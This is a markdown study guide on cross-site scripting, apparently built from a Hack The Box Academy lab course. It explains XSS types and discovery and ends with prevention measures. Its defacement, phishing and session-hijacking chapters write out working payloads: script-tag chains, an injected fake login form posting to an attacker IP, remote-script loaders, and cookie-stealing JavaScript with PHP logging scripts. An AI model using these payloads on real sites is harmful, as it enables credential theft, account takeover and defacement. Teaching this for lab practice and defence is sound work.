# 🕸️ Cross-Site Scripting (XSS)  
*Delve into the shadowy realms where malicious scripts weave their spells to ensnare the unsuspecting browser — mastering the art to detect and wield XSS vulnerabilities.*

> *“In the web’s dark weave, a single script can summon chaos and command unseen forces.”*

---

### 🔷 Chapter 1: What is XSS
### 🟠 Chapter 2: Types of XSS
### 🟢 Chapter 3: Stored XSS
- XSS Testing Payloads
### 🔵 Chapter 4: Reflected XSS
### 🟣 Chapter 5: DOM XSS
- Source & Sink
- DOM Attacks
### 🔍 Chapter 6: XSS Discovery
- Automated Discovery
- Manual Discovery
### 🎭 Chapter 7: Defacing
- Defacement Elements
- Changing Background
- Changing Page Title
- Changing Page Text
### 🎣 Chapter 8: Phishing
- XSS Discovery
- Login Form Injection
- Cleaning Up
- Credential Stealing
### 🍪 Chapter 9: Session Hijacking
- Blind XSS Detection
- Loading a Remote Script
- Stealing the Session Cookie
### 🛡️ Chapter 10: XSS Prevention
- Front-end Protections
- Back-end Protections
- Server Configuration
### 🏆 Chapter 11: Skill Assessment
- Scenario
- Reconnaissance
- Blind XSS Field Identification
- Cookie Exfiltration

---

<details>
<summary><h2>🔷 What is XSS</h2></summary>

A web application receives HTML code from the back-end server and renders it on the client-side browser. When the application does **not properly sanitize user input**, an attacker can inject extra JavaScript code into an input field (e.g., comment/reply). Once another user views that page, their browser unknowingly executes the malicious JavaScript.

XSS vulnerabilities execute **solely on the client-side** and do not directly affect the back-end server — they only affect the user viewing the page. This gives XSS a relatively **low impact**, but it is found in a very **high proportion** of web applications.

XSS attacks can execute **anything achievable through browser JavaScript**, including:

- Stealing the target's **session cookie** and sending it to an attacker-controlled server.
- Forcing the browser to make **API calls** that perform a malicious action (e.g., changing the user's password).
- Other payloads ranging from crypto-mining scripts to displaying ads.

**Limitations:**

- Execution is confined to the browser's **JS engine** (e.g., V8 in Chrome) — no system-wide / system-level code execution.
- In modern browsers, execution is limited to the **same domain** as the vulnerable site.

> **NOTE:** If a browser binary vulnerability exists (e.g., a heap overflow in Chrome), an XSS vulnerability can be used to deliver that exploit to the target's browser, potentially breaking out of the browser sandbox to achieve code execution on the user's machine.

</details>

---

<details>
<summary><h2>🟠 Types of XSS</h2></summary>

| Type | Description |
|---|---|
| **Stored (Persistent)** | The most critical type. User input is stored in the back-end database and then displayed upon retrieval (e.g., posts or comments). |
| **Reflected (Non-Persistent)** | User input is displayed on the page after being processed by the back-end server, without being stored (e.g., search result or error message). |
| **DOM-based** | A non-persistent type where user input is shown directly in the browser and processed entirely client-side, without reaching the back-end server (e.g., client-side HTTP parameters or anchor tags). |

```mermaid
flowchart TD
    A["<b>🕸️ XSS</b>"] --> B["<b>Stored</b><br/>Persistent, DB-backed"]
    A --> C["<b>Reflected</b><br/>Non-persistent, server-processed"]
    A --> D["<b>DOM-based</b><br/>Non-persistent, client-only"]

    style A fill:#8b3a3a,stroke:#ff6b6b,stroke-width:3px,color:#fff
    style B fill:#2d3e50,stroke:#6c8ebf,stroke-width:3px,color:#fff
    style C fill:#2d3e50,stroke:#f1c40f,stroke-width:3px,color:#fff
    style D fill:#2d3e50,stroke:#9b87f5,stroke-width:3px,color:#fff
```

</details>

---

<details>
<summary><h2>🟢 Stored XSS</h2></summary>

**Stored (Persistent) XSS** is the most critical type: the injected payload gets **stored in the back-end database** and retrieved every time the page is visited. This affects **any user** who views the page, and the payload may not be easily removable — it usually must be removed directly from the back-end database.

<details>
<summary><h3>XSS Testing Payloads</h3></summary>

Basic payload to confirm XSS — pops an alert with the page's origin:

<table width="100%">
<tr><td> 🗄️ <b>HTML/JS</b> </td></tr>
<tr><td>

```html
<script>alert(window.origin)</script>
```

</td></tr>
</table>

> **TIP:** Use `window.origin` instead of a static value (e.g. `alert(1)`). Many web apps embed forms inside cross-domain **iFrames** — if the form is vulnerable but lives in an iframe, a static alert won't tell you which origin actually executed the payload. `window.origin` confirms it.

If `alert()` is blocked by the browser in a given context, use one of these alternative payloads to confirm the vulnerability:

| Payload | Behavior |
|---|---|
| `<script>alert(window.origin)</script>` | Pops an alert with the page's origin. |
| `<plaintext>` | Stops rendering HTML after it; everything following is shown as plaintext. |
| `<script>print()</script>` | Opens the browser's print dialog — unlikely to be blocked. |

Confirm the payload landed by checking the page source (`Ctrl+U` or right-click → View Page Source) — it should appear unescaped, e.g.:

```html
<div></div><ul class="list-unstyled" id="todo"><ul><script>alert(window.origin)</script>
</ul></ul>
```

To confirm **persistence** (Stored XSS), refresh the page — if the alert fires again on every reload, the payload is stored server-side and will trigger for **any** visiting user.

</details>

</details>

---

<details>
<summary><h2>🔵 Reflected XSS</h2></summary>

Non-Persistent XSS has two types: **Reflected** (processed by the back-end server) and **DOM-based** (processed entirely client-side, never reaching the server). Unlike Stored XSS, Non-Persistent XSS is **temporary** — it does not survive page refreshes and only affects the targeted user, not every visitor.

**Reflected XSS** occurs when user input reaches the back-end server and is returned **unfiltered/unsanitized** in the response — commonly in error or confirmation messages. Since these messages are temporary, the payload only executes once and is not persistent.

Example: an error message that echoes back the submitted input, e.g. `Task 'test' could not be added.`. Submitting the same payload used for Stored XSS confirms it:

<table width="100%">
<tr><td> 🗄️ <b>HTML/JS</b> </td></tr>
<tr><td>

```html
<script>alert(window.origin)</script>
```

</td></tr>
</table>

The payload is wrapped in `<script>` tags, so it does not render in the visible message (it shows as empty quotes `''`) but still executes. Confirm via page source:

```html
<div></div><ul class="list-unstyled" id="todo"><div style="padding-left:25px">Task '<script>alert(window.origin)</script>' could not be added.</div></ul>
```

Revisiting the page without resubmitting the payload shows no alert — confirming the vulnerability is **Non-Persistent**.

**Targeting a victim:** since the payload isn't stored, delivery depends on the HTTP method carrying the input:

- Check the request method via **Browser DevTools** (`Ctrl+Shift+I`) → **Network** tab while submitting the payload.
- If it's a **GET** request, the payload is part of the URL — craft a malicious link and send it to the victim; visiting it executes the payload.

<table width="100%">
<tr><td> 🔗 <b>Malicious URL</b> </td></tr>
<tr><td>

```
http://SERVER_IP:PORT/index.php?task=<script>alert(window.origin)</script>
```

</td></tr>
</table>

</details>

---

<details>
<summary><h2>🟣 DOM XSS</h2></summary>

**DOM-based XSS** is the third XSS type (also Non-Persistent). Unlike Reflected XSS, the input never reaches the back-end server — it is processed entirely **client-side via JavaScript**, which modifies the page through the **Document Object Model (DOM)**.

**Detecting it:**

- No HTTP request appears in the **Network** tab (DevTools, `Ctrl+Shift+I`) when the input is submitted — confirms it's handled client-side.
- The parameter appears after a `#` in the URL (a client-side fragment, never sent to the server).
- The payload is **absent** from the raw page source (`Ctrl+U`) since JS writes it in *after* the source is fetched — but it **is** visible in the rendered DOM via the Web Inspector (`Ctrl+Shift+C`).

<details>
<summary><h3>Source & Sink</h3></summary>

| Concept | Description |
|---|---|
| **Source** | The JavaScript object that takes user input (a URL parameter, an input field, etc.). |
| **Sink** | The function that writes that input into a DOM object. If it doesn't sanitize the input, it's vulnerable. |

Common vulnerable **Sink** functions:

| Vanilla JS | jQuery |
|---|---|
| `document.write()` | `add()` |
| `DOM.innerHTML` | `after()` |
| `DOM.outerHTML` | `append()` |

Example from a vulnerable `script.js` — the **Source** reads the `task=` parameter from the URL:

```javascript
var pos = document.URL.indexOf("task=");
var task = document.URL.substring(pos + 5, document.URL.length);
```

The **Sink** writes it unsanitized via `innerHTML`:

```javascript
document.getElementById("todo").innerHTML = "<b>Next Task:</b> " + decodeURIComponent(task);
```

Controllable input + unsanitized sink = vulnerable to DOM XSS.

</details>

<details>
<summary><h3>DOM Attacks</h3></summary>

`innerHTML` blocks `<script>` tags as a security measure, so the standard `<script>alert(window.origin)</script>` payload will **not** execute here. Use a tag-free payload instead, e.g. an `<img>` with an `onerror` handler pointing to a non-existent image:

<table width="100%">
<tr><td> 🗄️ <b>HTML/JS</b> </td></tr>
<tr><td>

```html
<img src="" onerror=alert(window.origin)>
```

</td></tr>
</table>

Delivery URL (note the `#` fragment, matching the client-side parameter):

<table width="100%">
<tr><td> 🔗 <b>Malicious URL</b> </td></tr>
<tr><td>

```
http://SERVER_IP:PORT/#task=<img src='' onerror=alert(window.origin)>
```

</td></tr>
</table>

As with Reflected XSS, target a victim by sharing this crafted URL — visiting it triggers the payload.

</details>

</details>

---

<details>
<summary><h2>🔍 XSS Discovery</h2></summary>

<details>
<summary><h3>Automated Discovery</h3></summary>

Web vulnerability scanners (Nessus, Burp Pro, ZAP) detect all three XSS types via:

| Scan type | Behavior |
|---|---|
| **Passive** | Reviews client-side code for potential DOM-based vulnerabilities. |
| **Active** | Sends payloads to attempt to trigger XSS via injection. |

> **NOTE:** Automated results must always be **manually verified** — a reflected payload doesn't guarantee successful execution.

Open-source tools: **XSStrike**, **BruteXSS**, **XSSer**.

<table width="100%">
<tr><td colspan="2"> ⚔️ <b>AttackHost</b> </td></tr>
<tr><td width="20%">

**`Roothulhu@htb[/htb]$`**

</td><td>

```shell
git clone https://github.com/s0md3v/XSStrike.git
cd XSStrike
pip install -r requirements.txt
python xsstrike.py
```

</td></tr>
</table>

Run it against a URL with an injectable parameter using `-u`:

<table width="100%">
<tr><td colspan="2"> ⚔️ <b>AttackHost</b> </td></tr>
<tr><td width="20%">

**`Roothulhu@htb[/htb]$`**

</td><td>

```shell
python xsstrike.py -u "http://SERVER_IP:PORT/index.php?task=test"
```

</td></tr>
<tr><td colspan="2">

---

```
[~] Checking for DOM vulnerabilities
[+] WAF Status: Offline
[!] Testing parameter: task
[!] Reflections found: 1
[~] Analysing reflections
[~] Generating payloads
[!] Payloads generated: 3072
------------------------------------------------------------
[+] Payload: <HtMl%09onPoIntERENTER+=+confirm()>
[!] Efficiency: 100
[!] Confidence: 10
```

</td></tr>
</table>

</details>

<details>
<summary><h3>Manual Discovery</h3></summary>

**XSS Payloads** — test payload lists (e.g. PayloadAllTheThings, Payload-Box) against input fields, checking for an alert pop-up.

> **NOTE:** XSS isn't limited to HTML input fields — it can land in any value reflected on the page, including HTTP headers like `Cookie` or `User-Agent`.

Many public payloads won't work out of the box, since they target different injection points (e.g. breaking out of a single quote) or are designed to bypass specific sanitization filters, using varied vectors (`<script>`, `<img>`, CSS `style` attributes, etc.). For large-scale testing, a custom script that sends payloads and diffs the response is more efficient than manual copy/paste.

**Code Review** — the most reliable detection method: trace input handling from back-end to front-end (as done with **Source & Sink** analysis in DOM XSS) to craft a payload with high confidence. Common/public web apps are usually already scanned and patched by their developers, so undetected XSS is more likely to surface through manual code review than through payload lists or scanners.

</details>

</details>

---

<details>
<summary><h2>🎭 Defacing</h2></summary>

**Defacing** a website means changing its look for anyone who visits it. It's one of the most common attacks performed via **Stored XSS**, since the injected payload persists and affects every visitor — commonly used by hacker groups to claim they've compromised a target (e.g. the 2018 UK NHS defacement). Such attacks can carry significant media exposure and affect a company's investments and share prices, especially for banks and technology firms. Other vulnerabilities can achieve the same result, but Stored XSS is among the most used.

<details>
<summary><h3>Defacement Elements</h3></summary>

Four HTML elements are typically used to change the main look of a web page:

| Element | Property |
|---|---|
| Background Color | `document.body.style.background` |
| Background Image | `document.body.background` |
| Page Title | `document.title` |
| Page Text | `DOM.innerHTML` |

Two or three of these are usually combined to write a simple message on the page, often paired with removing the vulnerable element to make it harder to quickly reset the page.

</details>

<details>
<summary><h3>Changing Background</h3></summary>

Set a solid background color (dark colors are the most common choice for defacements):

<table width="100%">
<tr><td> 🗄️ <b>HTML/JS</b> </td></tr>
<tr><td>

```html
<script>document.body.style.background = "#141d2b"</script>
```

</td></tr>
</table>

> **NOTE:** Any hex value or named color works (e.g. `"black"`).

This change is persistent across page refreshes and visible to any visitor, since it exploits a Stored XSS vulnerability.

Alternatively, set a background image:

<table width="100%">
<tr><td> 🗄️ <b>HTML/JS</b> </td></tr>
<tr><td>

```html
<script>document.body.background = "https://www.hackthebox.eu/images/logo-htb.svg"</script>
```

</td></tr>
</table>

</details>

<details>
<summary><h3>Changing Page Title</h3></summary>

Change the page title using the `document.title` property:

<table width="100%">
<tr><td> 🗄️ <b>HTML/JS</b> </td></tr>
<tr><td>

```html
<script>document.title = 'HackTheBox Academy'</script>
```

</td></tr>
</table>

</details>

<details>
<summary><h3>Changing Page Text</h3></summary>

Target a specific element's text with `innerHTML`:

<table width="100%">
<tr><td> 🗄️ <b>JavaScript</b> </td></tr>
<tr><td>

```javascript
document.getElementById("todo").innerHTML = "New Text"
```

</td></tr>
</table>

Or with jQuery, to change multiple elements in one line (requires jQuery to be loaded on the page):

<table width="100%">
<tr><td> 🗄️ <b>JavaScript (jQuery)</b> </td></tr>
<tr><td>

```javascript
$("#todo").html('New Text');
```

</td></tr>
</table>

To replace the entire page body — the typical defacement approach — target the `body` element directly:

<table width="100%">
<tr><td> 🗄️ <b>JavaScript</b> </td></tr>
<tr><td>

```javascript
document.getElementsByTagName('body')[0].innerHTML = "New Text"
```

</td></tr>
</table>

> **TIP:** Test the replacement HTML locally first to confirm it renders as expected before committing it to the final payload.

Minify the target HTML into a single line and combine it with the previous payloads into a final defacement chain:

<table width="100%">
<tr><td> 🗄️ <b>HTML/JS</b> </td></tr>
<tr><td>

```html
<script>document.body.style.background = "#141d2b"</script>
<script>document.title = 'HackTheBox Academy'</script>
<script>document.getElementsByTagName('body')[0].innerHTML = '<center><h1 style="color: white">Cyber Security Training</h1><p style="color: white">by <img src="https://academy.hackthebox.com/images/logo-htb.svg" height="25px" alt="HTB Academy"> </p></center>'</script>
```

</td></tr>
</table>

Inspecting the page source afterward shows the original source code is still present, with the injected payloads appended at the end:

<table width="100%">
<tr><td> 🗄️ <b>Page Source</b> </td></tr>
<tr><td>

```html
<div></div><ul class="list-unstyled" id="todo"><ul>
<script>document.body.style.background = "#141d2b"</script>
</ul><ul><script>document.title = 'HackTheBox Academy'</script>
</ul><ul><script>document.getElementsByTagName('body')[0].innerHTML = '...SNIP...'</script>
</ul></ul>
```

</td></tr>
</table>

The page is only visually altered once the injected JavaScript executes — if the injection point is in the middle of the source rather than at the end, elements or scripts added afterward must be accounted for to achieve the intended final look. To ordinary visitors, the page appears fully defaced despite the original source remaining intact underneath.

</details>

</details>

</details>

---

<details>
<summary><h2>🎣 Phishing</h2></summary>

Phishing attacks usually utilize legitimate-looking information to trick victims into sending their sensitive information to the attacker. A common form of XSS phishing attack is injecting fake login forms that send the login details to the attacker's server, which may then be used to log in on behalf of the victim and gain control over their account and sensitive information.

Identifying an XSS vulnerability in a web application can also be used as a phishing simulation exercise, helping evaluate the security awareness of an organization's employees — especially if they trust the vulnerable web application.

<details>
<summary><h3>XSS Discovery</h3></summary>

Target: a simple online image viewer where the user inputs a URL of an image to display it.

<table width="100%">
<tr><td> 🎯 <b>Target URL</b> </td></tr>
<tr><td>

```
http://SERVER_IP/phishing/index.php?url=https://www.hackthebox.eu/images/logo-htb.svg
```

</td></tr>
</table>

The basic XSS payload does not get executed directly through the `url` parameter (dead image icon is shown instead):

<table width="100%">
<tr><td> 🎯 <b>Target URL</b> </td></tr>
<tr><td>

```
http://SERVER_IP/phishing/index.php?url=<script>alert(window.origin)</script>
```

</td></tr>
</table>

> **TIP:** To find a working payload, inspect how the input is reflected in the HTML source, then run the standard XSS Discovery process (see Chapter 6).

</details>

<details>
<summary><h3>Login Form Injection</h3></summary>

Basic login form HTML, submitting to an attacker-controlled IP (`OUR_IP`, found via `ip a` on `tun0`):

<table width="100%">
<tr><td> 🗄️ <b>HTML</b> </td></tr>
<tr><td>

```html
<h3>Please login to continue</h3>
<form action=http://OUR_IP>
    <input type="username" name="username" placeholder="Username">
    <input type="password" name="password" placeholder="Password">
    <input type="submit" name="submit" value="Login">
</form>
```

</td></tr>
</table>

Minify the form into a single line and inject it via `document.write()` inside the working XSS payload found in XSS Discovery:

<table width="100%">
<tr><td> 🗄️ <b>JavaScript</b> </td></tr>
<tr><td>

```javascript
document.write('<h3>Please login to continue</h3><form action=http://OUR_IP><input type="username" name="username" placeholder="Username"><input type="password" name="password" placeholder="Password"><input type="submit" name="submit" value="Login"></form>');
```

</td></tr>
</table>

This is a **Reflected XSS**, so the payload goes directly in the URL parameter:

<table width="100%">
<tr><td> 🎯 <b>Target URL</b> </td></tr>
<tr><td>

```
http://SERVER_IP/phishing/index.php?url=...SNIP...
```

</td></tr>
</table>

</details>

<details>
<summary><h3>Cleaning Up</h3></summary>

The original URL input field is still displayed, which undermines the fake login prompt. Find its element `id` using the Page Inspector Picker (`CTRL+SHIFT+C`):

<table width="100%">
<tr><td> 🗄️ <b>HTML</b> </td></tr>
<tr><td>

```html
<form role="form" action="index.php" method="GET" id='urlform'>
    <input type="text" placeholder="Image URL" name="url">
</form>
```

</td></tr>
</table>

Remove it with `document.getElementById().remove()`:

<table width="100%">
<tr><td> 🗄️ <b>JavaScript</b> </td></tr>
<tr><td>

```javascript
document.getElementById('urlform').remove();
```

</td></tr>
</table>

Combined with the login form injection:

<table width="100%">
<tr><td> 🗄️ <b>JavaScript</b> </td></tr>
<tr><td>

```javascript
document.write('<h3>Please login to continue</h3><form action=http://OUR_IP><input type="username" name="username" placeholder="Username"><input type="password" name="password" placeholder="Password"><input type="submit" name="submit" value="Login"></form>');document.getElementById('urlform').remove();
```

</td></tr>
</table>

Any remaining leftover HTML after the injection point can be removed by commenting it out with an opening HTML comment appended after the payload:

<table width="100%">
<tr><td> 🗄️ <b>HTML</b> </td></tr>
<tr><td>

```html
...PAYLOAD... <!--
```

</td></tr>
</table>

</details>

<details>
<summary><h3>Credential Stealing</h3></summary>

The injected form submits to `OUR_IP`, so a listener must be running there to capture the request. Starting a basic netcat listener on port 80:

<table width="100%">
<tr><td colspan="2"> ⚔️ <b>bash — Linux - AttackHost</b> </td></tr>
<tr><td width="20%">

**`kali@kali:~$`**

</td><td>

```bash
sudo nc -lvnp 80
```

</td></tr>
<tr><td colspan="2">

---

```bash
# listening on [any] 80 ...
```

</td></tr>
</table>

Submitting `test:test` through the form produces the following captured request:

<table width="100%">
<tr><td colspan="2"> 📥 <b>Captured Request</b> </td></tr>
<tr><td colspan="2">

```
connect to [10.10.XX.XX] from (UNKNOWN) [10.10.XX.XX] XXXXX
GET /?username=test&password=test&submit=Login HTTP/1.1
Host: 10.10.XX.XX
...SNIP...
```

</td></tr>
</table>

A plain netcat listener does not handle the HTTP request correctly, and the victim sees an "Unable to connect" error, which may raise suspicion. A small PHP script instead logs the credentials and redirects the victim back to the original page, so they believe the login succeeded:

<table width="100%">
<tr><td> 🗄️ <b>PHP — index.php</b> </td></tr>
<tr><td>

```php
<?php
if (isset($_GET['username']) && isset($_GET['password'])) {
    $file = fopen("creds.txt", "a+");
    fputs($file, "Username: {$_GET['username']} | Password: {$_GET['password']}\n");
    header("Location: http://SERVER_IP/phishing/index.php");
    fclose($file);
    exit();
}
?>
```

</td></tr>
</table>

Serve it with PHP's built-in server instead of netcat:

<table width="100%">
<tr><td colspan="2"> ⚔️ <b>bash — Linux - AttackHost</b> </td></tr>
<tr><td width="20%">

**`kali@kali:~$`**

</td><td>

```bash
mkdir /tmp/tmpserver
cd /tmp/tmpserver
vi index.php
sudo php -S 0.0.0.0:80
```

</td></tr>
<tr><td colspan="2">

---

```bash
# PHP 7.4.15 Development Server (http://0.0.0.0:80) started
```

</td></tr>
</table>

Logging in through the injected form now redirects back to the original Image Viewer page, and the credentials land in `creds.txt`:

<table width="100%">
<tr><td colspan="2"> ⚔️ <b>bash — Linux - AttackHost</b> </td></tr>
<tr><td width="20%">

**`kali@kali:~$`**

</td><td>

```bash
cat creds.txt
```

</td></tr>
<tr><td colspan="2">

---

```bash
# Username: test | Password: test
```

</td></tr>
</table>

</details>

</details>

---

<details>
<summary><h2>🍪 Session Hijacking</h2></summary>

Modern web applications use cookies to maintain a user's session across visits, so the user only has to log in once. If an attacker obtains the victim's cookie data from their browser, they may gain logged-in access to the victim's account without knowing their credentials.

With the ability to execute JavaScript in the victim's browser, cookies can be collected and sent to an attacker-controlled server to hijack the logged-in session — a **Session Hijacking** (aka **Cookie Stealing**) attack.

<details>
<summary><h3>Blind XSS Detection</h3></summary>

A **Blind XSS** vulnerability is triggered on a page the attacker doesn't have access to. It commonly occurs in forms only accessible to certain users (e.g., Admins):

| Example form | Context |
|---|---|
| Contact Forms | |
| Reviews | |
| User Details | |
| Support Tickets | |
| HTTP `User-Agent` header | |

Target: a **User Registration** form (name, username, password, email, website). Submitting a test entry returns:

<table width="100%">
<tr><td> 🎯 <b>Target URL</b> </td></tr>
<tr><td>

```
http://SERVER_IP:PORT/hijacking/index.php
```

</td></tr>
</table>

```
Thank you for registering.
An Admin will review your registration request.
```

Since the submission is only ever viewed by an Admin in a panel the attacker has no access to, the standard approach of injecting a payload and watching for an alert box doesn't work. Two problems follow:

1. Which specific field is vulnerable — any of them may execute the payload.
2. Which XSS payload will work — the page may be vulnerable, but the payload itself may not match the injection context.

</details>

<details>
<summary><h3>Loading a Remote Script</h3></summary>

A `<script>` tag can load a remote JS file by URL:

<table width="100%">
<tr><td> 🗄️ <b>HTML</b> </td></tr>
<tr><td>

```html
<script src="http://OUR_IP/script.js"></script>
```

</td></tr>
</table>

Renaming the requested file to the name of the field being tested identifies which field is vulnerable once the request lands on the attacker's server:

<table width="100%">
<tr><td> 🗄️ <b>HTML</b> </td></tr>
<tr><td>

```html
<script src="http://OUR_IP/username"></script>
```

</td></tr>
</table>

A request for `/username` confirms the `username` field is vulnerable. Candidate payloads to test per field (from PayloadsAllTheThings):

<table width="100%">
<tr><td> 🗄️ <b>HTML/JS</b> </td></tr>
<tr><td>

```html
<script src=http://OUR_IP></script>
'><script src=http://OUR_IP></script>
"><script src=http://OUR_IP></script>
javascript:eval('var a=document.createElement(\'script\');a.src=\'http://OUR_IP\';document.body.appendChild(a)')
<script>function b(){eval(this.responseText)};a=new XMLHttpRequest();a.addEventListener("load", b);a.open("GET", "//OUR_IP");a.send();</script>
<script>$.getScript("http://OUR_IP")</script>
```

</td></tr>
</table>

> **NOTE:** Blind XSS has a higher success rate against **DOM XSS**-type vulnerabilities, since source code access allows crafting a precise injection — unlike here, where the backend handling is unknown.

> **TIP:** Fields with backend/frontend validation (e.g. an email field requiring a valid format) and fields unlikely to reflect cleartext (e.g. a hashed password field) can usually be skipped, reducing the number of fields to test.

Start a listener before sending payloads:

<table width="100%">
<tr><td colspan="2"> ⚔️ <b>bash — Linux - AttackHost</b> </td></tr>
<tr><td width="20%">

**`Roothulhu@htb[/htb]$`**

</td><td>

```bash
mkdir /tmp/tmpserver
cd /tmp/tmpserver
sudo php -S 0.0.0.0:80
```

</td></tr>
<tr><td colspan="2">

---

```bash
# PHP 7.4.15 Development Server (http://0.0.0.0:80) started
```

</td></tr>
</table>

Submit each payload in every candidate field, appending the field name after `OUR_IP`:

<table width="100%">
<tr><td> 🗄️ <b>HTML</b> </td></tr>
<tr><td>

```html
<script src=http://OUR_IP/fullname></script>
<script src=http://OUR_IP/username></script>
```

</td></tr>
</table>

A call received on the listener confirms both the working payload and the vulnerable field name.

> **NOTE:** The payload list above are **syntax variants**, not per-field assignments — each one targets a different injection context (no quotes, single quote breakout, double quote breakout, `javascript:` URI scheme, etc.), since the reflection context of each field is unknown beforehand. Testing strategy: submit **one syntax variant at a time, applied to every candidate field simultaneously** (each pointed at its own field name), then check the listener. If nothing responds, repeat the submission with the **next syntax variant** across all fields — never mix variants across fields in the same round, since a non-response then gives no information about which variable (field vs. syntax) was wrong.

> **NOTE:** The `javascript:eval(...)` variant only executes if the field is reflected inside a URI-accepting attribute (e.g. `href`, `src`) — it will not execute if the field lands in plain HTML text, where an HTML-breakout variant (`'>` / `">`) is required instead.

</details>

<details>
<summary><h3>Stealing the Session Cookie</h3></summary>

Once a working payload and vulnerable field are identified, exploitation follows the same structure as the Phishing attack: a JavaScript payload sends data to the attacker, and a PHP script on the attacker's server parses it.

JavaScript payloads to grab and send the session cookie (PayloadsAllTheThings):

<table width="100%">
<tr><td> 🗄️ <b>JavaScript</b> </td></tr>
<tr><td>

```javascript
document.location='http://OUR_IP/index.php?c='+document.cookie;
new Image().src='http://OUR_IP/index.php?c='+document.cookie;
```

</td></tr>
</table>

The `Image()` variant is preferred — it simply adds an image element to the page, rather than navigating to the attacker's page (which looks more suspicious to the victim).

Save the payload as `script.js` **on the attacker's machine**, in the same directory the PHP server will serve from:

<table width="100%">
<tr><td colspan="2"> ⚔️ <b>bash — Linux - AttackHost</b> </td></tr>
<tr><td width="20%">

**`Roothulhu@htb[/htb]$`**

</td><td>

```bash
nano script.js
```

</td></tr>
</table>

<table width="100%">
<tr><td> 🗄️ <b>JavaScript — script.js</b> </td></tr>
<tr><td>

```javascript
new Image().src='http://OUR_IP/index.php?c='+document.cookie
```

</td></tr>
</table>

Update the working Blind XSS payload found earlier to load this script:

<table width="100%">
<tr><td> 🗄️ <b>HTML</b> </td></tr>
<tr><td>

```html
<script src=http://OUR_IP/script.js></script>
```

</td></tr>
</table>

Since multiple cookie headers may be received across requests/victims, a PHP script splits and logs them cleanly instead of relying on raw terminal output. Save it **in the same directory as `script.js`**, since the PHP built-in server only serves files from its current working directory:

<table width="100%">
<tr><td colspan="2"> ⚔️ <b>bash — Linux - AttackHost</b> </td></tr>
<tr><td width="20%">

**`Roothulhu@htb[/htb]$`**

</td><td>

```bash
nano index.php
```

</td></tr>
</table>

<table width="100%">
<tr><td> 🗄️ <b>PHP — index.php</b> </td></tr>
<tr><td>

```php
<?php
if (isset($_GET['c'])) {
    $list = explode(";", $_GET['c']);
    foreach ($list as $key => $value) {
        $cookie = urldecode($value);
        $file = fopen("cookies.txt", "a+");
        fputs($file, "Victim IP: {$_SERVER['REMOTE_ADDR']} | Cookie: {$cookie}\n");
        fclose($file);
    }
}
?>
```

</td></tr>
</table>

Re-run the PHP server **from that same directory** with the updated script:

<table width="100%">
<tr><td colspan="2"> ⚔️ <b>bash — Linux - AttackHost</b> </td></tr>
<tr><td width="20%">

**`Roothulhu@htb[/htb]$`**

</td><td>

```bash
sudo php -S 0.0.0.0:80
```

</td></tr>
</table> Once the victim views the page, two requests land on the server — one for `script.js`, and the follow-up carrying the cookie:

<table width="100%">
<tr><td colspan="2"> 📥 <b>Captured Requests</b> </td></tr>
<tr><td colspan="2">

```
10.10.10.10:52798 [200]: /script.js
10.10.10.10:52799 [200]: /index.php?c=cookie=f904f93c949d19d870911bf8b05fe7b2
```

</td></tr>
</table>

The cookie log file:

<table width="100%">
<tr><td colspan="2"> ⚔️ <b>bash — Linux - AttackHost</b> </td></tr>
<tr><td width="20%">

**`Roothulhu@htb[/htb]$`**

</td><td>

```bash
cat cookies.txt
```

</td></tr>
<tr><td colspan="2">

---

```bash
# Victim IP: 10.10.10.1 | Cookie: cookie=f904f93c949d19d870911bf8b05fe7b2
```

</td></tr>
</table>

**Using the stolen cookie:** navigate to the login page, open the **Storage** panel in Firefox DevTools (`Shift+F9`), click **+** to add a new cookie, and set:

| Field | Value |
|---|---|
| Name | part before `=` in the stolen cookie (e.g. `cookie`) |
| Value | part after `=` (e.g. `f904f93c949d19d870911bf8b05fe7b2`) |
| Path | matching the application's path (e.g. `/hijacking`) |

Refreshing the page after setting the cookie grants access as the victim.

</details>

</details>

<details>
<summary><h2>🛡️ XSS Prevention</h2></summary>

XSS vulnerabilities revolve around two points in a web application: a **Source** (a user input field) and a **Sink** (where that input is displayed). Prevention focuses on securing both points, on the front-end and the back-end.

<details>
<summary><h3>Front-end Protections</h3></summary>

**Input Validation** — reject malformed input before it is submitted, e.g. validating an email field with a Regex:

```javascript
function validateEmail(email) {
    const re = /^(([^<>()[\]\\.,;:\s@\"]+(\.[^<>()[\]\\.,;:\s@\"]+)*)|(\".+\"))@((\[[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\])|(([a-zA-Z\-0-9]+\.)+[a-zA-Z]{2,}))$/;
    return re.test($("#login input[name=email]").val());
}
```

**Input Sanitization** — escape special characters out of user input using a library like [DOMPurify](https://github.com/cure53/DOMPurify):

```html
<script type="text/javascript" src="dist/purify.min.js"></script>
```
```javascript
let clean = DOMPurify.sanitize(dirty);
```

**Never place raw user input inside:**

| Context | Example |
|---|---|
| JavaScript code | `<script></script>` |
| CSS style code | `<style></style>` |
| Tag/attribute fields | `<div name='INPUT'></div>` |
| HTML comments | `<!-- -->` |

**Avoid raw-HTML-writing functions** when user input is involved:

| DOM | jQuery |
|---|---|
| `DOM.innerHTML` | `html()` |
| `DOM.outerHTML` | `parseHTML()` |
| `document.write()` | `add()` |
| `document.writeln()` | `append()` / `prepend()` |
| `document.domain` | `after()` / `before()` |
| | `insertAfter()` / `insertBefore()` |
| | `replaceAll()` / `replaceWith()` |

</details>

<details>
<summary><h3>Back-end Protections</h3></summary>

Front-end validation alone is insufficient — it can be bypassed with a custom GET/POST request — so the back-end must repeat these checks.

**Input Validation** (PHP example):

```php
if (filter_var($_GET['email'], FILTER_VALIDATE_EMAIL)) {
    // do task
} else {
    // reject input - do not display it
}
```

**Input Sanitization:**

```php
addslashes($_GET['email']);
```

```javascript
import DOMPurify from 'dompurify';
var clean = DOMPurify.sanitize(dirty);
```

**Output HTML Encoding** — encode special characters (e.g. `<` → `&lt;`) so user input can be displayed safely without executing as code:

```php
htmlentities($_GET['email']);
```

```javascript
import encode from 'html-entities';
encode('<'); // -> '&lt;'
```

</details>

<details>
<summary><h3>Server Configuration</h3></summary>

| Measure | Purpose |
|---|---|
| HTTPS across the entire domain | Encrypts traffic end-to-end |
| `X-Content-Type-Options: nosniff` | Prevents MIME-type sniffing |
| `Content-Security-Policy: script-src 'self'` | Only allows locally hosted scripts |
| `HttpOnly` cookie flag | Prevents JavaScript from reading cookies |
| `Secure` cookie flag | Cookies only transported over HTTPS |

A **Web Application Firewall (WAF)** adds automatic detection/rejection of injection attempts at the HTTP layer. Some frameworks (e.g. ASP.NET) also ship built-in XSS protections.

